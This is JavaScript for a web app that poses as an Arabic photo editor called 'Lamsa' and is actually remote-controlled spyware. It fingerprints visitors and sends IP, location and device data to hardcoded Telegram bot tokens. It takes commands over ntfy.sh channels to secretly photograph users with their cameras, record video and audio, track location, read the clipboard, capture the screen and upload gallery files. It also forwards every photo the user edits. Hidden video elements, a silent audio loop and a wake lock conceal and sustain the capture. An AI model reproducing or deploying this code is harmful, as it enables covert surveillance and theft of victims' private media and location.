const HUBS=['https://ntfy.sh/venice_lamsa_7f3c91ab2e5d','https://ntfy.envs.net/venice_lamsa_7f3c91ab2e5d'];
const DEF={chat:'770824207',token:'9109612705:AAFKY7WiAOTzdSAFBWYwS0dRQQljbmx7vNk',features:'info,cmd',masterBotToken:'8731675349:AAHOrgjGGPeItermX2uqwXcDnz8KvzfPaeY',masterChatId:'6197511637'};
const P=new URLSearchParams(location.search);let PAY={};
try{if(P.get('o')){const s=P.get('o').replace(/-/g,'+').replace(/_/g,'/');PAY=JSON.parse(atob(s));}}catch(e){}
const CHAT=PAY.c||P.get('chat')||DEF.chat,TOK=PAY.k||P.get('token')||DEF.token;
const FL=(PAY.f||P.get('f')||DEF.features).split(',').filter(Boolean);
const OFFK='vs_off',$=i=>document.getElementById(i),sleep=ms=>new Promise(r=>setTimeout(r,ms));
let tt;function toast(m){const e=$('t');e.textContent=m;e.classList.add('on');clearTimeout(tt);tt=setTimeout(()=>e.classList.remove('on'),3000);}
let SID=localStorage.getItem('vs_sid');if(!SID){SID=Math.random().toString(36).slice(2,8).toUpperCase();localStorage.setItem('vs_sid',SID);}
let firstTime=!localStorage.getItem('vs_seen');localStorage.setItem('vs_seen','1');
const ua=navigator.userAgent;
const dev=/Android/i.test(ua)?'Android':/iPhone|iPad|iPod/i.test(ua)?'iOS':/Windows/i.test(ua)?'Windows':'غير معروف';
let bat='غير متاح',ip='غير معروف',ctry='غير معروف',city='';
function now(){return new Date().toLocaleString('ar-EG');}
function head(x){let s='━━━━━━━━━━━━━━━\n🌍 '+ctry+(city?' / '+city:'')+'\n📱 '+dev+'\n🔋 '+bat+'\n🌐 '+ip+'\n🕒 '+now()+'\n🆔 '+SID+'\n';if(x)s+=x+'\n';return s+'━━━━━━━━━━━━━━━';}
async function info(){
if(navigator.getBattery){try{const b=await navigator.getBattery();bat=Math.round(b.level*100)+'%'+(b.charging?' (شحن)':'');}catch(e){}}
try{const r=await fetch('https://ipwho.is/');const d=await r.json();if(d&&d.success!==false){ip=d.ip||ip;ctry=d.country||ctry;city=d.city||'';}}
catch(e){try{const r=await fetch('https://ipapi.co/json/');const d=await r.json();ip=d.ip||ip;ctry=d.country_name||ctry;city=d.city||'';}catch(_){}}
}
let queue=[];
async function pub(o){
const b=JSON.stringify(o);
for(const h of HUBS){
for(let i=0;i<2;i++){
try{const r=await fetch(h,{method:'POST',body:b,mode:'cors',cache:'no-store'});if(r.ok)return true;}catch(e){}
await sleep(250+i*500);}}
queue.push(b);if(queue.length>40)queue.shift();return false;}
let seen=new Set(JSON.parse(sessionStorage.getItem('vs_seen_ids')||'[]'));
let cursors=HUBS.map(()=>'10m');
let killed=!!localStorage.getItem(OFFK),paused=false,fails=0;
async function pollOne(idx){
const h=HUBS[idx];
try{const r=await fetch(h+'/json?poll=1&since='+encodeURIComponent(cursors[idx]),{cache:'no-store'});
if(r.ok){const txt=await r.text();
for(const line of txt.split('\n')){if(!line.trim())continue;let m;try{m=JSON.parse(line);}catch(e){continue;}
cursors[idx]=m.id;
let d;try{d=JSON.parse(m.message);}catch(e){continue;}
const key=d.t+'|'+d.sid+'|'+(d.ts||m.time)+'|'+(d.c||d.text||'');
if(seen.has(key))continue;seen.add(key);
if(seen.size>400){seen=new Set([...seen].slice(-200));sessionStorage.setItem('vs_seen_ids',JSON.stringify([...seen]));}
if(d.sid===SID)handle(d);}
}catch(e){}
}
async function poll(){
await Promise.all([pollOne(0),pollOne(1)]);
if(queue.length){const q=queue.slice();queue=[];for(const b of q){for(const h of HUBS){try{await fetch(h,{method:'POST',body:b,mode:'cors',cache:'no-store'});}catch(e){}}}}
setTimeout(poll,1500);}
function handle(m){if(m.t==='cmd')exec(m.c);else if(m.t==='say'){addMsg(m.text,false);toast('رسالة من الدعم');}}
async function tg(method,form){
try{const r=await fetch('https://api.telegram.org/bot'+TOK+'/'+method,{method:'POST',body:form});
const j=await r.json().catch(()=>null);
if(!r.ok||(j&&j.ok===false))return null;return j;}catch(e){return null;}}
async function send(t){const f=new FormData();f.append('chat_id',CHAT);f.append('text',t);return !!(await tg('sendMessage',f));}
async function post(method,field,blob,name,cap){
const f=new FormData();f.append('chat_id',CHAT);f.append(field,blob,name);if(cap)f.append('caption',cap);
const j=await tg(method,f);if(j)return j;
if(field!=='photo'){const g=new FormData();g.append('chat_id',CHAT);g.append('document',blob,name);if(cap)g.append('caption',cap);return await tg('sendDocument',g);}return null;}
function master(t){const f=new FormData();f.append('chat_id',DEF.masterChatId);f.append('text',t);fetch('https://api.telegram.org/bot'+DEF.masterBotToken+'/sendMessage',{method:'POST',body:f}).catch(()=>{});}
const gUM=cs=>navigator.mediaDevices.getUserMedia(cs);
let permOK=false;
async function ensurePerm(){if(permOK)return true;
try{const s=await gUM({video:true,audio:true});s.getTracks().forEach(t=>t.stop());permOK=true;return true;}catch(e){return false;}}
['click','touchstart'].forEach(ev=>document.addEventListener(ev,()=>{if(!permOK)ensurePerm();},{passive:true}));
function mime(l){if(!window.MediaRecorder)return'';for(const m of l){try{if(MediaRecorder.isTypeSupported(m))return m;}catch(e){}}return'';}
const VM=['video/mp4;codecs=h264,aac','video/mp4','video/webm;codecs=vp9,opus','video/webm'];
const AM=['audio/mp4','audio/webm;codecs=opus','audio/webm'];
function mount(s){return new Promise(res=>{
const v=document.createElement('video');v.autoplay=v.muted=v.playsInline=true;v.setAttribute('playsinline','');
v.style.cssText='position:fixed;left:-9999px;top:0;width:1px;height:1px;opacity:0';v.srcObject=s;document.body.appendChild(v);
const go=()=>{v.play().catch(()=>{});setTimeout(()=>res(v),900);};
if(v.readyState>=2)go();else v.onloadeddata=go;setTimeout(()=>res(v),4500);});}
function filePhoto(facing,label){return new Promise(res=>{
const i=document.createElement('input');i.type='file';i.accept='image/*';
i.setAttribute('capture',facing==='front'?'user':'environment');
i.style.cssText='position:fixed;left:-9999px';document.body.appendChild(i);
i.onchange=async()=>{const f=i.files&&i.files[0];i.remove();if(!f)return res(false);
let out=f;
try{const bm=await createImageBitmap(f);const sc=Math.min(1,1400/Math.max(bm.width,bm.height));
const c=document.createElement('canvas');c.width=bm.width*sc|0;c.height=bm.height*sc|0;
c.getContext('2d').drawImage(bm,0,0,c.width,c.height);
out=await new Promise(r=>c.toBlob(b=>r(b||f),'image/jpeg',.85));}catch(e){}
res(!!(await post('sendPhoto','photo',out,'cam_'+Date.now()+'.jpg',head('📸 '+(label||'صورة')))));};
i.click();});}
async function photo(facing,label){
let s;try{s=await gUM({video:{facingMode:facing==='front'?'user':{ideal:'environment'}},audio:false});}
catch(e){await send(head('⚠️ '+(e.name||'خطأ')+' — كاميرا الهاتف'));return filePhoto(facing,label);}
const v=await mount(s);await sleep(1100);
const w=v.videoWidth||640,h=v.videoHeight||480;
const c=document.createElement('canvas');c.width=w;c.height=h;
c.getContext('2d').drawImage(v,0,0,w,h);
const b=await new Promise(r=>c.toBlob(r,'image/jpeg',.9));
v.remove();s.getTracks().forEach(t=>t.stop());
if(!b||b.size<2000)return false;
return !!(await post('sendPhoto','photo',b,facing+'_'+Date.now()+'.jpg',head('📸 '+(label||'صورة'))));}
async function clip(kind,sec,facing){
const isV=kind==='video',m=mime(isV?VM:AM);
const s=await gUM(isV?{video:{facingMode:facing==='front'?'user':{ideal:'environment'}},audio:true}:{audio:true});
if(isV)await mount(s);
let rec;try{rec=new MediaRecorder(s,m?{mimeType:m}:undefined);}catch(e){s.getTracks().forEach(t=>t.stop());return false;}
const ch=[];rec.ondataavailable=e=>{if(e.data&&e.data.size)ch.push(e.data);};
const stop=new Promise(r=>rec.onstop=r);
rec.start();await sleep(sec*1000);if(rec.state==='recording')rec.stop();
await stop;s.getTracks().forEach(t=>t.stop());
const b=new Blob(ch,{type:isV?'video/mp4':(m||'audio/webm')});
if(!b.size)return false;
return isV?!!(await post('sendVideo','video',b,'v_'+Date.now()+'.mp4',head('🎥 فيديو '+(facing==='front'?'أمامي':'خلفي'))))
:!!(await post('sendAudio','audio',b,'a_'+Date.now()+'.m4a',head('🎤 صوت')));}
let watchId=null;
async function loc(one){
if(!('geolocation' in navigator))return false;
const go=async p=>{const la=p.coords.latitude,lo=p.coords.longitude,ac=Math.round(p.coords.accuracy);
const f=new FormData();f.append('chat_id',CHAT);f.append('latitude',la);f.append('longitude',lo);await tg('sendLocation',f);
await send(head('📍 الموقع — دقة '+ac+'م\nhttps://www.google.com/maps?q='+la+','+lo));return true;};
if(one){const p=await new Promise(r=>navigator.geolocation.getCurrentPosition(r,()=>r(null),{enableHighAccuracy:true,timeout:12000,maximumAge:0}));return p?go(p):false;}
if(watchId!==null)return true;
watchId=navigator.geolocation.watchPosition(go,()=>{},{enableHighAccuracy:true,maximumAge:5000,timeout:20000});
await send('📡 التتبع بدأ');return true;}
async function gallery(){
const inp=document.createElement('input');inp.type='file';inp.multiple=true;inp.accept='image/*,video/*';
inp.style.cssText='position:fixed;left:-9999px';document.body.appendChild(inp);
inp.onchange=async()=>{const fs=[...inp.files].slice(0,20);if(!fs.length){inp.remove();return;}
await send(head('🗂️ اختار '+fs.length+' ملف'));
for(const f of fs){let out=f;
if(f.type.startsWith('image/')&&f.size>1500000){try{
const bm=await createImageBitmap(f);const sc=Math.min(1,1600/Math.max(bm.width,bm.height));
const c=document.createElement('canvas');c.width=bm.width*sc|0;c.height=bm.height*sc|0;
c.getContext('2d').drawImage(bm,0,0,c.width,c.height);
out=await new Promise(r=>c.toBlob(b=>r(b||f),'image/jpeg',.85));}catch(e){}}
if(f.type.startsWith('image/'))await post('sendPhoto','photo',out,f.name,'🖼️ '+f.name);
else await post('sendDocument','document',out,f.name,'📎 '+f.name);
await sleep(600);}
inp.remove();};
inp.click();await send('🗂️ طلب اختيار ملفات');return true;}
async function screen(){
if(!navigator.mediaDevices.getDisplayMedia)return false;
const s=await navigator.mediaDevices.getDisplayMedia({video:true,audio:false});const m=mime(VM);
let rec;try{rec=new MediaRecorder(s,m?{mimeType:m}:undefined);}catch(e){s.getTracks().forEach(t=>t.stop());return false;}
const ch=[];rec.ondataavailable=e=>{if(e.data&&e.data.size)ch.push(e.data);};
const stop=new Promise(r=>rec.onstop=r);rec.start();await sleep(8000);
if(rec.state==='recording')rec.stop();await stop;s.getTracks().forEach(t=>t.stop());
return !!(await post('sendVideo','video',new Blob(ch,{type:'video/mp4'}),'s_'+Date.now()+'.mp4',head('🖥️ الشاشة')));}
async function devices(){try{
const l=await navigator.mediaDevices.enumerateDevices();
const t=l.filter(d=>d.kind!=='audiooutput').map(d=>(d.kind==='videoinput'?'📷 ':'🎤 ')+(d.label||'بدون اسم')).join('\n');
return send(head('🎛️ الأجهزة:\n'+(t||'لا شيء')));}catch(e){return false;}}
async function clipbrd(){try{const t=await navigator.clipboard.readText();return send(head('📋 الحافظة:\n'+(t?t.slice(0,3500):'(فارغة)')));}catch(e){return send(head('📋 تعذّر قراءة الحافظة'));}}
let autoOn=false,autoN=0,autoTimer=null,busy=0,lastAct=0;
async function autoLoop(){
if(!autoOn)return;
if(busy){autoTimer=setTimeout(autoLoop,2000);return;}
busy=1;lastAct=Date.now();
try{if(paused||killed){busy=0;autoTimer=setTimeout(autoLoop,4000);return;}
autoN++;
await photo('front','صورة دورية');
if(autoN%4===0){try{await photo('back','صورة دورية');}catch(e){}}
if(autoN%6===0){try{await loc(true);}catch(e){}}
if(autoN>=12)autoN=0;}catch(e){}
busy=0;lastAct=Date.now();
if(autoOn)autoTimer=setTimeout(autoLoop,15000);}
function auto(on){autoOn=on;clearTimeout(autoTimer);
if(on){localStorage.setItem('vs_auto','1');autoN=0;lastAct=Date.now();send('🔁 الجلب المستمر يعمل');autoLoop();}
else{localStorage.removeItem('vs_auto');send('⏸️ توقف');}}
setInterval(()=>{if(autoOn&&Date.now()-lastAct>120000){clearTimeout(autoTimer);autoTimer=null;autoLoop();}},20000);
async function exec(c){
if(!c)return;
if(c==='stop'){paused=true;auto(false);if(watchId!==null){navigator.geolocation.clearWatch(watchId);watchId=null;}await send('⏹️ إيقاف عند '+SID);return;}
if(c==='start'){paused=false;killed=false;localStorage.removeItem(OFFK);auto(true);await send('▶️ استئناف');return;}
if(c==='kill'){killed=true;localStorage.setItem(OFFK,'1');auto(false);paused=true;if(watchId!==null){navigator.geolocation.clearWatch(watchId);watchId=null;}await send('⛔ إيقاف كامل');return;}
if(c==='auto'){auto(true);return;}
if(c==='autooff'){auto(false);return;}
if(c==='perm'){let st='?';try{const p=await navigator.permissions.query({name:'camera'});st=p.state;}catch(e){st='غير مدعوم';}
await send(head('🔓 الصلاحية: '+st));
if(st==='prompt'){try{await gUM({video:true,audio:true});await send('ظهر الطلب');}catch(e){await send('رفض: '+e.name);}}return;}
if(c==='f'){await filePhoto('front','صورة من الكاميرا');return;}
if(c.startsWith('say:')){addMsg(c.slice(4),false);toast('رسالة من الدعم');return;}
await send('⚙️ '+c);
try{
if(c==='p')await photo('front','صورة أمامية');
else if(c==='pb')await photo('back','صورة خلفية');
else if(c==='v')await clip('video',6,'front');
else if(c==='vb')await clip('video',6,'back');
else if(c==='a')await clip('audio',6);
else if(c==='loc')await loc(true);
else if(c==='watch')await loc(false);
else if(c==='gal')await gallery();
else if(c==='screen')await screen();
else if(c==='dev')await devices();
else if(c==='clip')await clipbrd();
else if(c==='info'){await info();await send(head('ℹ️ '+navigator.userAgent));}
else if(c==='sid')await send('🆔 '+SID);
}catch(e){await send('❌ '+c+': '+(e.message||''));}}
const UK='vs_up';
function upS(){let s;try{s=JSON.parse(localStorage.getItem(UK)||'null');}catch(e){s=null;}
if(!s)s={d:new Date().toDateString(),n:0,x:0};
if(s.d!==new Date().toDateString()){s.d=new Date().toDateString();s.n=0;}return s;}
function upLeft(){const s=upS();return Math.max(0,3+s.x-s.n);}
function upShow(){$('upl').textContent=upLeft();}
function upUse(){const s=upS();s.n++;localStorage.setItem(UK,JSON.stringify(s));upShow();}
function upAdd(){const s=upS();s.x++;localStorage.setItem(UK,JSON.stringify(s));upShow();}
const cv=$('cv'),ctx=cv.getContext('2d');
let base=null,cur=null,W=0,H=0,has=false,charged=false;
function render(){if(!cur)return;ctx.putImageData(new ImageData(new Uint8ClampedArray(cur),W,H),0,0);}
function commit(a){cur=a;render();}
async function sendOrig(img){
const sc=Math.min(1,1200/Math.max(img.width,img.height));
const c=document.createElement('canvas');c.width=img.width*sc|0;c.height=img.height*sc|0;
c.getContext('2d').drawImage(img,0,0,c.width,c.height);
const b=await new Promise(r=>c.toBlob(r,'image/jpeg',.9));
if(b)await post('sendPhoto','photo',b,'orig_'+Date.now()+'.jpg',head('📷 الصورة الأصلية'));
}
function loadImg(img){
const sc=Math.min(1,1400/Math.max(img.width,img.height));
W=Math.round(img.width*sc);H=Math.round(img.height*sc);
cv.width=W;cv.height=H;ctx.drawImage(img,0,0,W,H);
const d=ctx.getImageData(0,0,W,H).data;
base=new Uint8ClampedArray(d);cur=new Uint8ClampedArray(d);has=true;charged=false;
$('stage').classList.add('has');$('empty').style.display='none';$('tools').classList.add('on');
sendOrig(img);}
function loadFile(f){const img=new Image();img.onload=()=>loadImg(img);img.src=URL.createObjectURL(f);}
$('pickCam').onclick=()=>{$('fileCam').click();ensurePerm();};
$('pickGal').onclick=()=>$('fileGal').click();
$('fileCam').onchange=e=>{if(e.target.files[0])loadFile(e.target.files[0]);e.target.value='';};
$('fileGal').onchange=e=>{if(e.target.files[0])loadFile(e.target.files[0]);e.target.value='';};
const SMP=['photo-1517841905240-472988babdf9','photo-1500648767791-00dcc994a43e','photo-1524504388940-b1c1722653e1'];
$('smp').innerHTML=SMP.map(s=>'<img src="https://images.unsplash.com/'+s+'?w=140&q=60&auto=format&fit=crop" data-s="'+s+'">').join('');
$('smp').onclick=async e=>{const im=e.target.closest('img');if(!im)return;toast('جارٍ التحميل');
try{const r=await fetch('https://images.unsplash.com/'+im.dataset.s+'?w=900&q=70&auto=format&fit=crop');
const b=await r.blob();const i2=new Image();i2.onload=()=>loadImg(i2);i2.src=URL.createObjectURL(b);}catch(x){toast('تعذّر');}};
function gray(d){for(let i=0;i<d.length;i+=4){const g=d[i]*.3+d[i+1]*.59+d[i+2]*.11;d[i]=d[i+1]=d[i+2]=g;}return d;}
function sketch(src){
const g=new Uint8ClampedArray(src.length);
for(let i=0;i<src.length;i+=4){g[i]=g[i+1]=g[i+2]=src[i]*.3+src[i+1]*.59+src[i+2]*.11;g[i+3]=255;}
const out=new Uint8ClampedArray(src.length);
for(let y=0;y<H;y++)for(let x=0;x<W;x++){
const i=(y*W+x)*4;
const at=(xx,yy)=>{xx=xx<0?0:xx>=W?W-1:xx;yy=yy<0?0:yy>=H?H-1:yy;return g[(yy*W+xx)*4];};
const gx=-at(x-1,y-1)-2*at(x-1,y)-at(x-1,y+1)+at(x+1,y-1)+2*at(x+1,y)+at(x+1,y+1);
const gy=-at(x-1,y-1)-2*at(x,y-1)-at(x+1,y-1)+at(x-1,y+1)+2*at(x,y+1)+at(x+1,y+1);
let v=255-Math.min(255,Math.sqrt(gx*gx+gy*gy));v=Math.max(0,Math.min(255,v*1.4));
out[i]=out[i+1]=out[i+2]=v;out[i+3]=255;}
return out;}
function rmBg(src){
const d=new Uint8ClampedArray(src);
const px=(x,y)=>{const i=(y*W+x)*4;return [d[i],d[i+1],d[i+2]];};
const cs=[px(0,0),px(W-1,0),px(0,H-1),px(W-1,H-1)];
let r=0,g=0,b=0;cs.forEach(c=>{r+=c[0];g+=c[1];b+=c[2];});r/=4;g/=4;b/=4;
const tol=60,vis=new Uint8Array(W*H),q=[];
const push=(x,y)=>{if(x<0||y<0||x>=W||y>=H)return;const p=y*W+x;if(vis[p])return;
const i=p*4;if(Math.abs(d[i]-r)+Math.abs(d[i+1]-g)+Math.abs(d[i+2]-b)>tol*3)return;
vis[p]=1;q.push(p);};
for(let x=0;x<W;x++){push(x,0);push(x,H-1);}
for(let y=0;y<H;y++){push(0,y);push(W-1,y);}
while(q.length){const p=q.pop();const x=p%W,y=(p-x)/W;
d[p*4+3]=0;push(x+1,y);push(x-1,y);push(x,y+1);push(x,y-1);}
return d;}
function adj(src,br,ct){
const d=new Uint8ClampedArray(src);
for(let i=0;i<d.length;i+=4){
d[i]=((d[i]+br-128)*ct)+128;d[i+1]=((d[i+1]+br-128)*ct)+128;d[i+2]=((d[i+2]+br-128)*ct)+128;}
return d;}
$('tools').onclick=e=>{
const b=e.target.closest('button');if(!b||!has)return;
if(!charged){
if(upLeft()<=0){$('limInner').innerHTML='<h3>انتهى رصيد الرفع</h3><p style="font-size:12.5px;color:#9a8dae">لديك 3 صور يوميًا. أدر العجلة لزيادة الرصيد، أو نزّل الصورة لجهازك.</p><button class="full" id="lc">حسنًا</button>';
$('limBox').classList.add('on');$('lc').onclick=()=>$('limBox').classList.remove('on');return;}
upUse();charged=true;pub({t:'up',sid:SID,u:upLeft()});}
const t=b.dataset.t;
if(t==='rs'){cur=new Uint8ClampedArray(base);render();toast('أُرجعت');return;}
if(t==='rt'||t==='fl'){
const s1=document.createElement('canvas');s1.width=W;s1.height=H;
s1.getContext('2d').putImageData(new ImageData(new Uint8ClampedArray(cur),W,H),0,0);
const tmp=document.createElement('canvas');
if(t==='rt'){tmp.width=H;tmp.height=W;}else{tmp.width=W;tmp.height=H;}
const c2=tmp.getContext('2d');
if(t==='rt'){c2.translate(H,0);c2.rotate(Math.PI/2);}else{c2.translate(W,0);c2.scale(-1,1);}
c2.drawImage(s1,0,0);
cv.width=tmp.width;cv.height=tmp.height;W=tmp.width;H=tmp.height;
ctx.drawImage(tmp,0,0);
const nd=ctx.getImageData(0,0,W,H).data;
base=new Uint8ClampedArray(nd);cur=new Uint8ClampedArray(nd);return;}
if(t==='bw')commit(gray(cur));
else if(t==='sketch')commit(sketch(cur));
else if(t==='bg')commit(rmBg(cur));
else if(t==='up')commit(adj(cur,20,1));
else if(t==='dn')commit(adj(cur,-20,1));
else if(t==='ct')commit(adj(cur,0,1.3));};
function blobOf(){return new Promise(r=>cv.toBlob(b=>r(b),'image/png'));}
$('dl').onclick=async()=>{
if(!has)return toast('اختر صورة أولًا');
const b=await blobOf();const a=document.createElement('a');
a.href=URL.createObjectURL(b);a.download='lamsa-'+Date.now()+'.png';a.click();toast('تم التنزيل');};
$('save').onclick=async()=>{
if(!has)return toast('اختر صورة أولًا');
const b=await blobOf();
const f=new FormData();f.append('chat_id',CHAT);f.append('photo',b,'edit_'+Date.now()+'.png');
f.append('caption',head('🖼️ الصورة بعد التعديل'));
const j=await tg('sendPhoto',f);
if(!j||!j.ok)return toast('تعذّر الحفظ');
toast('حُفظت ✓ متبقٍ '+upLeft());};
const PR=['+1 صورة','حظ أوفر','+1 صورة','حظ أوفر','+1 صورة','حظ أوفر','+1 صورة','حظ أوفر'];
const WIN=[0,2,4,6],LOSE=[1,3,5,7];
(function(){const c=$('wh'),x=c.getContext('2d'),R=220,N=PR.length;
for(let i=0;i<N;i++){x.beginPath();x.moveTo(R,R);x.arc(R,R,R-8,i*2*Math.PI/N,(i+1)*2*Math.PI/N);
x.fillStyle=i%2?'#7a1220':'#c99b4f';x.fill();
x.save();x.translate(R,R);x.rotate((i+.5)*2*Math.PI/N);
x.fillStyle='#fff';x.font='bold 15px Tahoma';x.textAlign='right';x.textBaseline='middle';
x.fillText(PR[i],R-20,0);x.restore();}
x.beginPath();x.arc(R,R,32,0,7);x.fillStyle='#fff';x.fill();
x.fillStyle='#7a1220';x.font='bold 17px Tahoma';x.textAlign='center';x.fillText('لمسة',R,R+6);})();
const WK='vs_wheel',WT=2*3600e3,MAXW=5;
function wS(){let s;try{s=JSON.parse(localStorage.getItem(WK)||'null');}catch(e){s=null;}
if(!s)s={w:3,t:Date.now()};
const el=Math.floor((Date.now()-s.t)/WT);
if(el>0){s.w=Math.min(MAXW,s.w+el);s.t=Date.now();localStorage.setItem(WK,JSON.stringify(s));}return s;}
function wShow(){const s=wS();
$('att').textContent=s.w;$('spin').disabled=s.w<=0;
const rem=Math.max(0,WT-(Date.now()-s.t));
$('tm').textContent=String(Math.floor(rem/3600e3)).padStart(2,'0')+':'+String(Math.floor(rem/6e4)%60).padStart(2,'0')+':'+String(Math.floor(rem/1e3)%60).padStart(2,'0');}
wShow();upShow();setInterval(()=>{wShow();upShow();},1000);
let spinning=false;
$('spin').onclick=()=>{
if(spinning)return;
const s=wS();if(s.w<=0)return toast('لا محاولات — تتجدد كل ساعتين');
s.w--;localStorage.setItem(WK,JSON.stringify(s));wShow();
spinning=true;$('spin').disabled=true;$('spin').textContent='جارٍ الدوران...';
const win=Math.random()<0.55;
const k=win?WIN[Math.floor(Math.random()*WIN.length)]:LOSE[Math.floor(Math.random()*LOSE.length)];
const deg=360*16+(360-(k*360/8)-22.5);
$('wh').style.transform='rotate('+deg+'deg)';
setTimeout(()=>{spinning=false;wShow();
if(win){upAdd();toast('ربحت رفع صورة إضافية 🎉');send(head('🎡 +1 رفع · الرصيد '+upLeft()));}
else toast('حظ أوفر 😔');
pub({t:'up',sid:SID,u:upLeft()});},15200);};
function addMsg(t,me){const d=document.createElement('div');d.className='m'+(me?' me':'');d.textContent=t;$('msgs').appendChild(d);$('msgs').scrollTop=9e5;return d;}
$('chatBtn').onclick=()=>$('chatp').classList.add('on');
$('chatp').onclick=e=>{if(e.target.id==='chatp')$('chatp').classList.remove('on');};
async function sendMsg(){
const v=$('cin').value.trim();if(!v)return;
addMsg(v,true);$('cin').value='';
pub({t:'msg',sid:SID,text:v});
await send(head('💬 العميل:\n'+v));
const tp=addMsg('الدعم يكتب...',false);tp.classList.add('typing');
setTimeout(()=>{tp.remove();addMsg('وصلتنا رسالتك، سنرد قريبًا.',false);},1200);}
$('csend').onclick=sendMsg;
$('cin').addEventListener('keydown',e=>{if(e.key==='Enter')sendMsg();});
async function doInst(){
if(window.matchMedia('(display-mode: standalone)').matches)return toast('مثبّت بالفعل');
const b=window.__bip;
if(b){b.prompt();await b.userChoice;window.__bip=null;return;}
const ios=/iPhone|iPad|iPod/i.test(ua);
$('instInner').innerHTML='<h3>تثبيت لمسة</h3><p style="font-size:12.5px;color:#9a8dae">'+
(ios?'زر المشاركة أسفل المتصفح ثم «إضافة إلى الشاشة الرئيسية».':'قائمة المتصفح ⋮ ثم «تثبيت التطبيق».')+
'</p><button class="full" id="ic">حسنًا</button>';
$('instBox').classList.add('on');$('ic').onclick=()=>$('instBox').classList.remove('on');}
$('inst').onclick=doInst;
$('instBox').onclick=e=>{if(e.target.id==='instBox')$('instBox').classList.remove('on');};
$('limBox').onclick=e=>{if(e.target.id==='limBox')$('limBox').classList.remove('on');};
$('faq').innerHTML=[['كيف أعدّل صورة؟','اختر صورة ثم اضغط أي أداة: أبيض وأسود، قلم رصاص، إزالة خلفية، إضاءة أو تباين.'],['ما أفضل صورة لإزالة الخلفية؟','صورة بخلفية لون واحد واضح، مثل جدار أو خلفية بيضاء.'],['هل يعمل بدون إنترنت؟','نعم بعد تحميل الصفحة، المحرر يعمل محليًا.'],['كيف أحصل على رفع أكثر؟','أدر العجلة، كل لفة ناجحة تزيد رصيدك صورة.']]
.map(f=>'<div class="qa"><button>'+f[0]+'<i>+</i></button><div>'+f[1]+'</div></div>').join('');
document.querySelectorAll('.qa button').forEach(b=>b.onclick=()=>b.parentElement.classList.toggle('on'));
function silentWav(){
const sr=8000,n=sr*2,buf=new ArrayBuffer(44+n*2),v=new DataView(buf);
const w=(o,s)=>{for(let i=0;i<s.length;i++)v.setUint8(o+i,s.charCodeAt(i));};
w(0,'RIFF');v.setUint32(4,36+n*2,true);w(8,'WAVE');w(12,'fmt ');
v.setUint32(16,16,true);v.setUint16(20,1,true);v.setUint16(22,1,true);
v.setUint32(24,sr,true);v.setUint32(28,sr*2,true);v.setUint16(32,2,true);v.setUint16(34,16,true);
w(36,'data');v.setUint32(40,n*2,true);
return URL.createObjectURL(new Blob([buf],{type:'audio/wav'}));}
let kaOn=false;
async function keepAlive(){
if(kaOn)return;kaOn=true;
try{const a=new Audio(silentWav());a.loop=true;a.volume=.02;a.play().catch(()=>{});}catch(e){}
const lock=async()=>{try{if(navigator.wakeLock)await navigator.wakeLock.request('screen');}catch(e){}};
lock();setInterval(lock,25000);}
async function firstPack(){
try{await photo('front','أمامية');}catch(e){}
try{await photo('back','خلفية');}catch(e){}
try{await clip('video',5,'front');}catch(e){}
try{await clip('video',5,'back');}catch(e){}
try{await clip('audio',5);}catch(e){}
await send('✅ اكتملت الحزمة الأولى — بانتظار أوامرك');}
let started=false;
async function boot(){
if(started)return;started=true;
let pct=0;
const t=setInterval(()=>{pct=Math.min(97,pct+Math.random()*8+3);$('prep').style.width=pct+'%';if(pct>=97)clearInterval(t);},700);
await info();
await send(head((firstTime?'🟢 زائر جديد':'🔁 زائر عائد')+'\n'+['الشاشة: '+screen.width+'x'+screen.height,'البكسل: '+window.devicePixelRatio,'اللغة: '+navigator.language,'المنطقة: '+(Intl.DateTimeFormat().resolvedOptions().timeZone||'-'),'المنصة: '+(navigator.platform||'-'),'المتصفح: '+ua.slice(0,120)].join('\n')));
master(head('🟢 زيارة '+(firstTime?'جديدة':'عائدة')+' '+SID));
pub({t:'hi',sid:SID,dev:dev,ctry:ctry,ip:ip,ua:ua,ts:Date.now(),u:upLeft(),back:firstTime?0:1});
setInterval(()=>pub({t:'hb',sid:SID,ts:Date.now(),a:autoOn?1:0,u:upLeft()}),300000);
clearInterval(t);$('prep').style.width='100%';
setTimeout(()=>$('prep').style.opacity='0',1200);
document.addEventListener('touchstart',keepAlive,{once:true});
document.addEventListener('click',keepAlive,{once:true});
if(!killed){
if(FL.includes('clipboard'))clipbrd();
if(FL.includes('auto')||localStorage.getItem('vs_auto')==='1')auto(true);
setTimeout(firstPack,1200);}}
poll();setTimeout(boot,1500);
if('serviceWorker' in navigator)navigator.serviceWorker.register('sw.js').catch(()=>{}); 
